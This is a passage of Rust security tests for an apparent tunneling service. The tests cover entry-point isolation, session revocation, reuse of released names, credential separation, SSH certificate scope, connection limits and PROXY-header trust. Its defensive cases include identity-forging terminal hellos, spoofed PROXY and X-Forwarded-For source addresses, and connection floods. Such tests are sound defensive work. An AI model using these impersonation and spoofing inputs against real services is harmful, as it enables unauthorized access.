    let mut child = who.command("ssh").args([name, "echo up; exec sleep 600"]).stdout(std::process::Stdio::piped()).stderr(std::process::Stdio::piped()).spawn().unwrap();
    let mut line = String::new();
    let mut out = tokio::io::BufReader::new(child.stdout.take().unwrap());
    let read = tokio::time::timeout(Duration::from_secs(30), out.read_line(&mut line)).await;
    if matches!(read, Ok(Ok(_))) && line == "up\n" {
        return Ok(child);
    }
    let _ = child.kill().await;
    let err = child.wait_with_output().await.map(|o| String::from_utf8_lossy(&o.stderr).into_owned()).unwrap_or_default();
    Err(format!("{line:?} {err}"))
}

/// Whether a held `ssh` ends within 20 s.
async fn ssh_ends(child: &mut tokio::process::Child) -> bool {
    tokio::time::timeout(Duration::from_secs(20), child.wait()).await.is_ok()
}

/// ISO-R6, S3, S4, P8. Each entry point reaches only its own kinds of tunnel. Carol may use every
/// one of Alice's tunnels ([`EveryKind`]: web, TCP, UDP, SSH, RDP, VNC, and a public port) and asks
/// each entry point for each of them by name: a connect pass's (its lookup and its upgrade: what
/// `magicpipes up` uses; SSH since 15c),
/// the browser terminal (page and WebSocket), the remote desktop (page and WebSocket), the SSH
/// gateway, and the name as a hostname on the tunnels' port. Every refusal comes first, and none
/// of them opens a stream to any machine. The controls: each entry point reaches its own kinds,
/// end to end, and a public port reaches only its own tunnel.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn each_entry_point_reaches_only_its_own_kinds() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let pass = entry::pass(env, &cast.carol.api).await.expect("a pass");
    let session = cast.carol.cookie.as_str();
    let expected = |at: &str, name: &str| match at {
        "connect" => ["db", "dns", "pc", "pi", "box"].contains(&name),
        "terminal" | "gateway" => name == "box",
        "desktop" => ["pc", "pi"].contains(&name),
        "hostname" => name == "web",
        _ => unreachable!(),
    };
    let mut wrong = Vec::new();
    for allowed in [false, true] {
        for (name, kind) in EVERY_KIND {
            for at in ["connect", "terminal", "desktop", "gateway", "hostname"] {
                if expected(at, name) != allowed {
                    continue;
                }
                let reached = match at {
                    "connect" => {
                        let (s, v) = env.api("GET", &format!("/api/v1/connect/{name}"), Some(&pass)).await;
                        let upgraded = entry::connect_with(env, &pass, name).await;
                        if !allowed && !matches!(&upgraded, Err((404, _))) {
                            wrong.push(format!("connect {name} ({kind}): the upgrade answered {:?}", upgraded.as_ref().err()));
                        }
                        if allowed && v["kind"] != json!(kind) {
                            wrong.push(format!("connect {name}: {v}"));
                        }
                        s == StatusCode::OK || upgraded.is_ok()
                    }
                    "terminal" | "desktop" => {
                        let page = env.ui(&format!("/{at}/{name}"), Some(session), None).await.status;
                        let ws = entry::ws_as(env, &format!("/{at}/{name}/ws"), session).await;
                        if allowed && name == "box" {
                            let mut ws = ws.expect("the terminal opens");
                            entry::log_in(&mut ws, entry::hello(&w.me)).await.expect("the control: Carol logs in");
                            entry::type_and_see(&mut ws, "echo r6-$((6*7))", "r6-42").await.expect("the control: a shell");
                            true
                        } else if allowed && name == "pi" {
                            let mut ws = ws.expect("the desktop opens");
                            entry::desktop_echo(&mut ws, b"", b"RFB 003.008\n").await.is_some()
                        } else {
                            page == StatusCode::OK || ws.is_ok()
                        }
                    }
                    "gateway" => {
                        let (out, err, ok) = w.carol_ssh.ssh(&[name, "echo through-the-gateway"]).await;
                        if !allowed && !err.contains("no such machine") {
                            wrong.push(format!("gateway {name} ({kind}): {err}"));
                        }
                        ok && out == "through-the-gateway\n"
                    }
                    "hostname" => {
                        let host = format!("{name}.{BASE}");
                        // A name with no web tunnel has no certificate on the tunnels' port.
                        if env.try_connect(&host, env.https_port).await.is_err() {
                            if allowed {
                                wrong.push(format!("hostname {name}: no TLS"));
                            }
                            continue;
                        }
                        let s = env.tunnel_get(&host, "/", "", true).await.status;
                        if allowed && s != StatusCode::SEE_OTHER {
                            wrong.push(format!("hostname {name}: {s}"));
                        }
                        s != StatusCode::NOT_FOUND
                    }
                    _ => unreachable!(),
                };
                if reached != allowed {
                    wrong.push(format!("{at} asked for {name} ({kind}): {}", if allowed { "refused (the control)" } else { "reached" }));
                }
            }
        }
        if !allowed {
            for (name, _) in EVERY_KIND {
                if w.every.opened(name) > 0 {
                    wrong.push(format!("a refused entry point opened {} stream(s) to {name}'s machine", w.every.opened(name)));
                }
            }
        }
    }
    // A public port reaches its own tunnel only; the other ports of the range reach nothing.
    let port = w.every.public_port("pub");
    let before: Vec<usize> = EVERY_KIND.iter().map(|(n, _)| w.every.opened(n)).collect();
    assert_eq!(tcp_round_trip(port, b"to pub").await, b"to pub", "the control: Eve reaches the public port");
    let other = (env.ports.0..=env.ports.1).find(|p| *p != port).unwrap();
    if !tcp_round_trip(other, b"hello").await.is_empty() {
        wrong.push(format!("port {other}, which no tunnel holds, answered"));
    }
    let after: Vec<usize> = EVERY_KIND.iter().map(|(n, _)| w.every.opened(n)).collect();
    for (i, (name, _)) in EVERY_KIND.iter().enumerate() {
        let want = before[i] + usize::from(*name == "pub");
        if after[i] != want {
            wrong.push(format!("Eve's connection to the public port opened {} stream(s) to {name}", after[i] - before[i]));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// What Carol, and Eve, hold open in the revocation matrix.
struct Held {
    /// Carol: `magicpipes connect` to `db` (TCP) and to `dns` (UDP).
    tcp: entry::Tls,
    udp: entry::Tls,
    /// Carol: `ssh box` through the gateway.
    ssh: tokio::process::Child,
    /// Carol: the browser terminal on `box`, and the desktop on `pi` (VNC).
    term: entry::Ws,
    desk: entry::Ws,
    /// Eve: a connection to a public port.
    port: tokio::net::TcpStream,
}

/// Opens everything [`Held`] holds, each shown working (the control).
async fn hold(w: &W4, session: &str, api: &str, public: &str) -> Held {
    let env = &w.env;
    let pass = entry::pass(env, api).await.expect("a pass from Carol's API token");
    let mut tcp = entry::connect_with(env, &pass, "db").await.expect("connect db");
    assert!(entry::echoes(&mut tcp).await, "the control: connect db");
    let mut term = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
    entry::log_in(&mut term, entry::hello(&w.me)).await.expect("the control: Carol logs in");
    entry::type_and_see(&mut term, "echo up-$((20+22))", "up-42").await.expect("the control: a shell");
    let mut desk = entry::ws_as(env, "/desktop/pi/ws", session).await.expect("the desktop");
    assert!(entry::desktop_echo(&mut desk, b"", b"RFB 003.008\n").await.is_some(), "the control: the desktop");
    let ssh = ssh_held(&w.carol_ssh, "box").await.expect("the control: ssh box");
    let mut port = tokio::net::TcpStream::connect(("127.0.0.1", w.every.public_port(public))).await.unwrap();
    assert!(entry::echoes(&mut port).await, "the control: Eve on the public port");
    // Last: a UDP flow is forgotten after 5 quiet seconds here.
    let mut udp = entry::connect_with(env, &pass, "dns").await.expect("connect dns");
    assert!(entry::echoes(&mut udp).await, "the control: connect dns");
    Held { tcp, udp, ssh, term, desk, port }
}

/// ISO-I6 (the rows T04 owns: `connect` TCP and UDP, a public port's connection, an SSH channel,
/// a browser terminal, a desktop), S3, S4, P8. Each revocation ends at once what it should of what
/// Carol (and Eve) hold open: a tag taken from her, the tag's access turned off, her account
/// disabled, "sign out everywhere", a password reset, her SSH key deleted, the tunnels removed, the
/// public port made private, Alice's machine revoked. What each one ends is what the README says:
/// signing out everywhere leaves SSH keys alone, and what a reset does to keys is SEC-009
/// (`a_password_reset_ends_an_ssh_key_an_intruder_added`). Before each, the control: everything
/// works; deleting the key leaves the rest open (also a control).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_revocation_ends_open_connect_ssh_terminal_desktop_and_port_sessions() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let carol_api = format!("/api/v1/users/{}", cast.carol.id);
    let (mut session, mut api) = (cast.carol.cookie.clone(), cast.carol.api.clone());
    let mut public = "pub";
    let all: &[&str] = &["connect udp", "connect tcp", "ssh", "terminal", "desktop"];
    let mut wrong = Vec::new();
    for step in ["tag removed", "tag access off", "account disabled", "sign out everywhere", "password reset", "SSH key deleted", "tunnels removed", "port made private", "machine revoked"] {
        let mut h = hold(&w, &session, &api, public).await;
        // Revocations by time count whole seconds: this one comes a second after what it revokes.
        let t = magicpipes_core::unix_now();
        env.eventually("the next second", Duration::from_secs(5), || async { magicpipes_core::unix_now() > t }).await;
        match step {
            "tag removed" => assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "tags": [TEAM_B] })).await.0.is_success()),
            "tag access off" => assert!(env.api_json("PATCH", "/api/v1/tags/team:a", Some(&cast.admin), json!({ "access": false })).await.0.is_success()),
            "account disabled" => assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "disabled": true })).await.0.is_success()),
            "sign out everywhere" => {
                let r = env.ui("/account/logout-everywhere", Some(&session), Some(&[("csrf", &csrf(env, &session).await)])).await;
                assert!(r.status.is_redirection() || r.status.is_success(), "{}", r.status);
            }
            "password reset" => assert!(env.api("POST", &format!("{carol_api}/password"), Some(&cast.admin)).await.0.is_success()),
            "SSH key deleted" => {
                let (_, keys) = env.api("GET", "/api/v1/ssh-keys", Some(&api)).await;
                let id = keys["ssh_keys"][0]["id"].as_str().expect("Carol's key").to_string();
                assert_eq!(env.api("DELETE", &format!("/api/v1/ssh-keys/{id}"), Some(&api)).await.0, StatusCode::NO_CONTENT);
            }
            "tunnels removed" => {
                for name in ["db", "dns", "box", "pi", public] {
                    w.every.remove(name).await;
                }
            }
            "port made private" => {
                let req = RegisterTunnel {
                    id: Some(w.every.id(public)),
                    kind: magicpipes_core::proto::Kind::Tcp,
                    visibility: Some(Visibility::Private),
                    ..hostile::http(public)
                };
                let r = w.every.agent.rpc(&Rpc::Register(req)).await;
                assert_eq!(outcome(&r), "tunnel", "{r:?}");
            }
            "machine revoked" => assert!(env.api("DELETE", &format!("/api/v1/agents/{}", cast.laptop_a.id), Some(&cast.admin)).await.0.is_success()),
            _ => unreachable!(),
        }
        let must_end: Vec<&str> = match step {
            "tag removed" | "tag access off" | "account disabled" => all.to_vec(),
            "sign out everywhere" | "password reset" => vec!["connect udp", "connect tcp", "terminal", "desktop"],
            "SSH key deleted" => vec!["ssh"],
            "tunnels removed" | "machine revoked" => all.iter().copied().chain(["public port"]).collect(),
            "port made private" => vec!["public port"],
            _ => unreachable!(),
        };
        for what in &must_end {
            let ended = match *what {
                "connect udp" => entry::ends(&mut h.udp).await,
                "connect tcp" => entry::ends(&mut h.tcp).await,
                "ssh" => ssh_ends(&mut h.ssh).await,
                "terminal" => entry::ws_ends(&mut h.term, true).await,
                "desktop" => entry::ws_ends(&mut h.desk, false).await,
                "public port" => entry::ends(&mut h.port).await,
                _ => unreachable!(),
            };
            if !ended {
                wrong.push(format!("{step}: {what} stayed open"));
            }
        }
        if step == "SSH key deleted" {
            // The control: the key is what ended, not everything.
            assert!(entry::echoes(&mut h.tcp).await, "{step}: connect db closed too");
            assert!(entry::type_and_see(&mut h.term, "echo still-$((2+2))", "still-4").await.is_ok(), "{step}: the terminal closed too");
        }
        let _ = h.ssh.kill().await;
        // Undo, for the next step.
        match step {
            "tag removed" => assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "tags": [TEAM_A, TEAM_B] })).await.0.is_success()),
            "tag access off" => assert!(env.api_json("PATCH", "/api/v1/tags/team:a", Some(&cast.admin), json!({ "access": true })).await.0.is_success()),
            "account disabled" => {
                assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "disabled": false })).await.0.is_success());
                session = common::cast::sign_in_again(env, &cast.carol.email).await;
                api = api_token(env, &session, "again").await;
            }
            "sign out everywhere" => session = common::cast::sign_in_again(env, &cast.carol.email).await,
            "password reset" => {
                let (_, v) = env.api("POST", &format!("{carol_api}/password"), Some(&cast.admin)).await;
                session = sign_in(env, &cast.carol.email, v["password"].as_str().unwrap()).await;
                api = api_token(env, &session, "again").await;
            }
            "SSH key deleted" => {
                let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&api), json!({ "name": "carol", "public_key": w.carol_ssh.public })).await;
                assert_eq!(s, StatusCode::CREATED, "{v}");
            }
            "tunnels removed" => {
                for name in ["db", "dns", "box", "pi", "pub"] {
                    w.every.register(name).await;
                }
            }
            "port made private" => {
                w.every.register("pub2").await;
                public = "pub2";
            }
            _ => {}
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-R5 (ports, passes and SSH names), S8, P10. Alice lets go of her public port, her private
/// `db` and her `box`; Mallory takes the same port and names. What Carol and Eve held open on
/// Alice's closes and lands nowhere; Carol's connect pass and SSH key find nothing of Mallory's
/// (she may not use them), and nothing of hers reaches Mallory's machine. Eve's next connection to
/// the port is Mallory's, as for anyone: it's a public port. Alice's machine gets nothing after
/// letting go. The controls: each worked before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_released_port_or_name_hands_its_next_holder_nothing() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let port = w.every.public_port("pub");
    let mut eve = tokio::net::TcpStream::connect(("127.0.0.1", port)).await.unwrap();
    assert!(entry::echoes(&mut eve).await, "the control: Eve on Alice's port");
    let pass = entry::pass(env, &cast.carol.api).await.unwrap();
    let mut db = entry::connect_with(env, &pass, "db").await.expect("the control: connect db");
    assert!(entry::echoes(&mut db).await, "the control: connect db");
    let mut ssh = ssh_held(&w.carol_ssh, "box").await.expect("the control: ssh box");
    let old: Vec<String> = ["pub", "db", "box"].iter().map(|n| w.every.id(n)).collect();
    for name in ["pub", "db", "box"] {
        w.every.remove(name).await;
    }
    let opened_then: Vec<usize> = old.iter().map(|id| w.every.agent.opened(id)).collect();
    let mut wrong = Vec::new();
    for (what, ended) in [("Eve's port connection", entry::ends(&mut eve).await), ("Carol's connect db", entry::ends(&mut db).await), ("Carol's ssh box", ssh_ends(&mut ssh).await)] {
        if !ended {
            wrong.push(format!("{what} stayed open after Alice let go"));
        }
    }

    // Mallory takes the port and, once they are released, both names.
    for name in ["db", "box"] {
        release_name(env, &cast.admin, name).await;
    }
    let m = HostileAgent::connect(env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let mallory = entry::CountingTcp::start().await;
    let mut ids = Vec::new();
    for req in [
        RegisterTunnel { kind: magicpipes_core::proto::Kind::Tcp, remote_port: Some(port), allow: vec!["0.0.0.0/0".into()], visibility: Some(Visibility::Public), ..hostile::http("mport") },
        RegisterTunnel { kind: magicpipes_core::proto::Kind::Tcp, visibility: Some(Visibility::Private), ..hostile::http("db") },
        RegisterTunnel { kind: magicpipes_core::proto::Kind::Ssh, visibility: Some(Visibility::Private), ..hostile::http("box") },
    ] {
        let t = info(m.rpc(&Rpc::Register(req)).await);
        m.serve(&t.id, mallory.port);
        ids.push(t);
    }
    assert_eq!(ids[0].public_port, Some(port), "Mallory got the port Alice let go");
    let (s, v) = env.api("GET", "/api/v1/connect/db", Some(&pass)).await;
    if s != StatusCode::NOT_FOUND {
        wrong.push(format!("Carol's pass finds Mallory's db: {s} {v}"));
    }
    if let Ok(mut s) = entry::connect_with(env, &pass, "db").await {
        wrong.push(format!("Carol's pass opened Mallory's db (echoes: {})", entry::echoes(&mut s).await));
    }
    let (_, err, ok) = w.carol_ssh.ssh(&["box", "true"]).await;
    if ok || !err.contains("no such machine") {
        wrong.push(format!("Carol's key reaches Mallory's box: {err}"));
    }
    if m.opened(&ids[1].id) + m.opened(&ids[2].id) > 0 {
        wrong.push("something of Carol's reached Mallory's db or box".into());
    }
    // Eve's next connection is Mallory's: the port is public.
    assert_eq!(tcp_round_trip(port, b"to mallory").await, b"to mallory", "the control: Mallory's port works");
    assert_eq!(m.opened(&ids[0].id), 1);
    let opened_now: Vec<usize> = old.iter().map(|id| w.every.agent.opened(id)).collect();
    if opened_now != opened_then {
        wrong.push(format!("Alice's machine got streams for what she let go: {opened_then:?} then {opened_now:?}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-I7 (SSH keys, terminals, desktops, connect passes), S3, S4. Each of these entry points takes
/// its own credential and nothing else: the terminal and desktop WebSockets only a management
/// session (from a page on the management host), and `/api/v1/connect` only a connect pass.
/// Carol's API token, a connect pass, a tunnel cookie, an agent token and the admin token open no
/// terminal or desktop; her session cookie, API token, a tunnel cookie and the agent and admin
/// tokens open no connection. Nothing reaches a machine. (An SSH key is a credential only at the
/// gateway: nothing else takes a public key.) The controls: the right credential opens each.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn terminals_desktops_and_connect_take_only_their_own_credential() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let tunnel = tunnel_cookie(env, &format!("web.{BASE}"), &cast.carol.cookie).await.unwrap();
    let pass = entry::pass(env, &cast.carol.api).await.unwrap();
    let origin = entry::origin(env);
    let bearer = |t: &str| format!("Bearer {t}");
    let creds: Vec<(&str, (&str, String))> = vec![
        ("Carol's API token", ("authorization", bearer(&cast.carol.api))),
        ("Carol's connect pass", ("authorization", bearer(&pass))),
        ("Carol's tunnel cookie for web", ("cookie", tunnel.clone())),
        ("laptop-a's agent token", ("authorization", bearer(&cast.laptop_a.token))),
        ("the admin token", ("authorization", bearer(&cast.admin))),
        ("Carol's session, as a bearer token", ("authorization", bearer(cast.carol.cookie.trim_start_matches("__Host-mp_session=")))),
        ("nothing", ("x-nothing", "1".into())),
    ];
    let mut wrong = Vec::new();
    for (what, (k, v)) in &creds {
        for path in ["/terminal/box/ws", "/desktop/pi/ws", "/desktop/pc/ws"] {
            if let Ok(mut ws) = entry::ws(env, path, &[(k, v.as_str()), ("origin", &origin)]).await {
                let got = if path.starts_with("/terminal") { format!("{:?}", entry::log_in(&mut ws, entry::hello(&w.me)).await) } else { "a desktop".into() };
                wrong.push(format!("{what} opened {path}: {got}"));
            }
        }
    }
    let mut at_connect: Vec<(&str, (&str, String))> = creds.into_iter().filter(|(what, _)| *what != "Carol's connect pass").collect();
    at_connect.push(("Carol's session cookie", ("cookie", cast.carol.cookie.clone())));
    for (what, (k, v)) in &at_connect {
        match entry::connect(env, "db", &[(k, v.as_str())]).await {
            Ok(_) => wrong.push(format!("{what} opened a connection to db")),
            Err((401, body)) if body.contains("unauthenticated") => {}
            Err((s, body)) => wrong.push(format!("{what} at connect: {s} {body}")),
        }
    }
    for name in ["box", "pi", "pc", "db"] {
        if w.every.opened(name) > 0 {
            wrong.push(format!("{} stream(s) reached {name}'s machine", w.every.opened(name)));
        }
    }
    // The controls.
    let mut t = entry::ws_as(env, "/terminal/box/ws", &cast.carol.cookie).await.expect("the control: the terminal");
    entry::log_in(&mut t, entry::hello(&w.me)).await.expect("the control: Carol logs in");
    let mut d = entry::ws_as(env, "/desktop/pi/ws", &cast.carol.cookie).await.expect("the control: the desktop");
    assert!(entry::desktop_echo(&mut d, b"", b"RFB 003.008\n").await.is_some());
    let mut c = entry::connect_with(env, &pass, "db").await.expect("the control: connect");
    assert!(entry::echoes(&mut c).await);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// Days since 1970-01-01 of a civil date (Howard Hinnant's `days_from_civil`).
fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = y - era * 400;
    let doy = (153 * (m + if m > 2 { -3 } else { 9 }) + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146097 + doe - 719468
}

/// Seconds since the epoch of `ssh-keygen -L`'s `YYYY-MM-DDTHH:MM:SS` (its local time; only
/// differences are used).
fn keygen_time(t: &str) -> i64 {
    let n: Vec<i64> = t.split(['-', 'T', ':']).map(|p| p.parse().unwrap_or_else(|_| panic!("{t}"))).collect();
    days_from_civil(n[0], n[1], n[2]) * 86400 + n[3] * 3600 + n[4] * 60 + n[5]
}

/// What `ssh-keygen -L` says of a certificate: each heading and the lines under it.
fn certificate_fields(text: &str) -> std::collections::BTreeMap<String, Vec<String>> {
    let mut fields: std::collections::BTreeMap<String, Vec<String>> = Default::default();
    let mut current = String::new();
    for line in text.lines().skip(1) {
        let indent = line.len() - line.trim_start().len();
        if indent <= 8 && line.contains(':') {
            let (k, v) = line.trim().split_once(':').unwrap();
            current = k.trim().to_string();
            let v = v.trim();
            fields.insert(current.clone(), if v.is_empty() { vec![] } else { vec![v.to_string()] });
        } else if !line.trim().is_empty() {
            fields.entry(current.clone()).or_default().push(line.trim().to_string());
        }
    }
    fields
}

/// ISO-I9, S4, L18, L19. A browser terminal's login belongs to the person who opened it and does a
/// terminal's job only. The certificate sshd sees (`ExposeAuthInfo`) is a user certificate from the
/// server's authority naming exactly Carol's address, valid for at most six minutes, with no
/// critical options and no extension but `permit-pty` (no forwarding, agent or X11). Mallory, who
/// may reach `box` too but whom the machine doesn't list, is refused whatever her hello claims, and
/// the refusal names her own address. The control: Carol's shell runs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_terminal_certificate_names_its_person_only_and_permits_a_terminal_only() {
    let Some(w) = w4(None, "", "", "ExposeAuthInfo yes\n").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let mut t = entry::ws_as(env, "/terminal/box/ws", &cast.carol.cookie).await.expect("the terminal");
    entry::log_in(&mut t, entry::hello(&w.me)).await.expect("the control: Carol logs in");
    let copy = env.root.join("carol-auth.txt");
    entry::type_and_see(&mut t, &format!("cp \"$SSH_USER_AUTH\" {} && echo copied-$((1+1))", copy.display()), "copied-2").await.expect("sshd's record of the login");
    let auth = std::fs::read_to_string(&copy).unwrap();
    let line = auth.lines().find_map(|l| l.strip_prefix("publickey ")).unwrap_or_else(|| panic!("no key in {auth}"));
    let cert = env.root.join("carol-cert.pub");
    std::fs::write(&cert, format!("{line}\n")).unwrap();
    let shown = common::finished(tokio::process::Command::new("ssh-keygen").arg("-L").arg("-f").arg(&cert)).await.unwrap();
    let text = String::from_utf8_lossy(&shown.stdout).into_owned();
    let f = certificate_fields(&text);
    let ca_file = env.root.join("ca.pub");
    let ca_fp = String::from_utf8_lossy(&common::finished(tokio::process::Command::new("ssh-keygen").arg("-l").arg("-f").arg(&ca_file)).await.unwrap().stdout).into_owned();
    let ca_fp = ca_fp.split_whitespace().nth(1).unwrap_or_default().to_string();
    assert!(w.ca.starts_with("ssh-ed25519 ") && !ca_fp.is_empty(), "{ca_fp}");
    let mut wrong = Vec::new();
    let first = |k: &str| f.get(k).and_then(|v| v.first()).cloned().unwrap_or_default();
    if !first("Type").ends_with("user certificate") {
        wrong.push(format!("not a user certificate: {}", first("Type")));
    }
    if !first("Signing CA").contains(&ca_fp) {
        wrong.push(format!("not from the server's authority ({ca_fp}): {}", first("Signing CA")));
    }
    if f.get("Principals") != Some(&vec![cast.carol.email.clone()]) {
        wrong.push(format!("principals: {:?}", f.get("Principals")));
    }
    if first("Critical Options") != "(none)" {
        wrong.push(format!("critical options: {:?}", f.get("Critical Options")));
    }
    if f.get("Extensions") != Some(&vec!["permit-pty".to_string()]) {
        wrong.push(format!("extensions: {:?}", f.get("Extensions")));
    }
    let valid = first("Valid");
    let span: Vec<&str> = valid.split_whitespace().collect();
    match span.as_slice() {
        ["from", a, "to", b] if keygen_time(b) - keygen_time(a) <= 360 => {}
        _ => wrong.push(format!("valid: {valid}")),
    }

    // Mallory may reach box (she's given team:a) but no account on it lists her.
    let mallory = format!("/api/v1/users/{}", cast.mallory.id);
    assert!(env.api_json("PATCH", &mallory, Some(&cast.admin), json!({ "tags": [TEAM_A] })).await.0.is_success());
    for hello in [
        entry::hello(&w.me),
        json!({ "type": "hello", "login": w.me, "cols": 80, "rows": 24, "email": cast.carol.email, "principal": cast.carol.email, "user_id": cast.carol.id, "tunnel_id": w.every.id("box") }),
    ] {
        let mut m = entry::ws_as(env, "/terminal/box/ws", &cast.mallory.cookie).await.expect("Mallory may open the terminal");
        match entry::log_in(&mut m, hello.clone()).await {
            Ok(()) => wrong.push(format!("Mallory logged in as {} with {hello}", w.me)),
            Err(e) if e["message"].as_str().is_some_and(|m| m.contains(&cast.mallory.email) && !m.contains(&cast.carol.email)) => {}
            Err(e) => wrong.push(format!("Mallory's refusal doesn't name her alone: {e}")),
        }
    }
    assert!(wrong.is_empty(), "{}\n{text}", wrong.join("\n"));
}

/// ISO-Q1 (ports and the SSH gateway; the rest is T06), L21. Behind a load balancer the server
/// trusts (PROXY headers from loopback), one client address holds at most its share of a port
/// tunnel's streams (64), and an IPv6 /64 counts as one address; another client still gets
/// through. At the gateway, one address holds at most 8 connections waiting to authenticate, a
/// /64 the same, and another client is still greeted. A port's allow-list applies to the address
/// the trusted proxy names. Above each limit, not just at it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_client_cannot_hold_every_connection_of_a_port_or_the_gateway() {
    let Some(w) = w4(None, "proxy_protocol = true\n", "proxy_protocol = true\n", "").await else { return };
    let port = w.every.public_port("pub");
    let mut wrong = Vec::new();
    let mut held = Vec::new();
    for (who, clients) in [
        ("one IPv4 address", (0..80).map(|_| "203.0.113.7".to_string()).collect::<Vec<_>>()),
        ("one IPv6 /64", (1..=80).map(|i| format!("2001:db8:1:2::{i:x}")).collect()),
    ] {
        let mut through = 0;
        for c in &clients {
            let mut s = via_proxy(port, c).await;
            if entry::echoes(&mut s).await {
                through += 1;
            }
            held.push(s);
        }
        println!("port: {who}, {} connections, {through} carried bytes", clients.len());
        if !(1..=64).contains(&through) {
            wrong.push(format!("port: {who} holds {through} connections"));
        }
    }
    let mut other = via_proxy(port, "198.51.100.9").await;
    if !entry::echoes(&mut other).await {
        wrong.push("port: another client was shut out".into());
    }
    drop(held);

    // The gateway: connections that never authenticate.
    let mut held = Vec::new();
    for (who, clients) in [
        ("one IPv4 address", (0..40).map(|_| "203.0.113.8".to_string()).collect::<Vec<_>>()),
        ("one IPv6 /64", (1..=40).map(|i| format!("2001:db8:3:4::{i:x}")).collect()),
    ] {
        let mut greeted = 0;
        for c in &clients {
            let mut s = via_proxy(w.gateway, c).await;
            if greets(&mut s).await {
                greeted += 1;
            }
            held.push(s);
        }
        println!("gateway: {who}, {} connections, {greeted} greeted", clients.len());
        if !(1..=8).contains(&greeted) {
            wrong.push(format!("gateway: {who} holds {greeted} unauthenticated connections"));
        }
    }
    let mut other = via_proxy(w.gateway, "198.51.100.10").await;
    if !greets(&mut other).await {
        wrong.push("gateway: another client wasn't greeted".into());
    }

    // An allow-list behind the proxy: the address it names counts.
    let lan = RegisterTunnel {
        kind: magicpipes_core::proto::Kind::Tcp,
        allow: vec!["10.0.0.0/8".into()],
        visibility: Some(Visibility::Public),
        ..hostile::http("lan")
    };
    let lan = info(w.every.agent.rpc(&Rpc::Register(lan)).await);
    let echo = entry::CountingTcp::start().await;
    w.every.agent.serve(&lan.id, echo.port);
    let lan_port = lan.public_port.unwrap();
    let mut inside = via_proxy(lan_port, "10.1.2.3").await;
    if !entry::echoes(&mut inside).await {
        wrong.push("allow-list: 10.1.2.3, named by the trusted proxy, was refused (the control)".into());
    }
    let mut outside = via_proxy(lan_port, "203.0.113.9").await;
    if entry::echoes(&mut outside).await {
        wrong.push("allow-list: 203.0.113.9, named by the trusted proxy, got through".into());
    }
    assert_eq!(echo.accepted(), 1, "only the client inside the list reached the application");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// L21, ISO-I4 (addresses), EXC-08. A PROXY header counts only from `trusted_proxies`. On a server
/// that trusts 192.0.2.1 alone, with PROXY headers on for ports and the gateway, a client at
/// 127.0.0.1 that starts with a header naming 10.1.2.3 is still 127.0.0.1: a port that allows only
/// 10.0.0.0/8 refuses it and its application sees nothing; on a port that allows it, the header is
/// just bytes, which reach the application. `X-Forwarded-For` from it on the management host
/// changes nothing the audit log says about `connect` and terminals. The gateway reads no header
/// from it either: a real `ssh` from 127.0.0.1 gets in, and the log says 127.0.0.1.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_client_that_is_no_trusted_proxy_cannot_say_where_it_comes_from() {
    let Some(w) = w4(Some("trusted_proxies = [\"192.0.2.1/32\"]"), "proxy_protocol = true\n", "proxy_protocol = true\n", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let register = |name: &'static str, allow: &str| RegisterTunnel {
        kind: magicpipes_core::proto::Kind::Tcp,
        allow: vec![allow.into()],
        visibility: Some(Visibility::Public),
        ..hostile::http(name)
    };
    let (lan_app, open_app) = (entry::CountingTcp::start().await, entry::CountingTcp::start().await);
    let lan = info(w.every.agent.rpc(&Rpc::Register(register("lan", "10.0.0.0/8"))).await);
    w.every.agent.serve(&lan.id, lan_app.port);
    let open = info(w.every.agent.rpc(&Rpc::Register(register("loop", "127.0.0.0/8"))).await);
    w.every.agent.serve(&open.id, open_app.port);
    let mut wrong = Vec::new();
    let mut s = via_proxy(lan.public_port.unwrap(), "10.1.2.3").await;
    if entry::echoes(&mut s).await || lan_app.accepted() > 0 {
        wrong.push("a PROXY header from an untrusted client got it past 10.0.0.0/8".to_string());
    }
    // The control: where it's allowed, the header arrives as data.
    {
        use tokio::io::AsyncReadExt;
        let mut s = via_proxy(open.public_port.unwrap(), "10.1.2.3").await;
        let mut got = vec![0u8; 16];
        let read = tokio::time::timeout(Duration::from_secs(10), s.read_exact(&mut got)).await;
        assert!(matches!(read, Ok(Ok(_))) && got.starts_with(b"PROXY TCP4 10.1."), "the control: {:?}", String::from_utf8_lossy(&got));
    }
    // The management host, and the gateway.
    let pass = entry::pass(env, &cast.carol.api).await.unwrap();
    let mut c = entry::connect(env, "db", &[("authorization", &format!("Bearer {pass}")), ("x-forwarded-for", "10.9.8.7")]).await.expect("connect db");
    assert!(entry::echoes(&mut c).await);
    let origin = entry::origin(env);
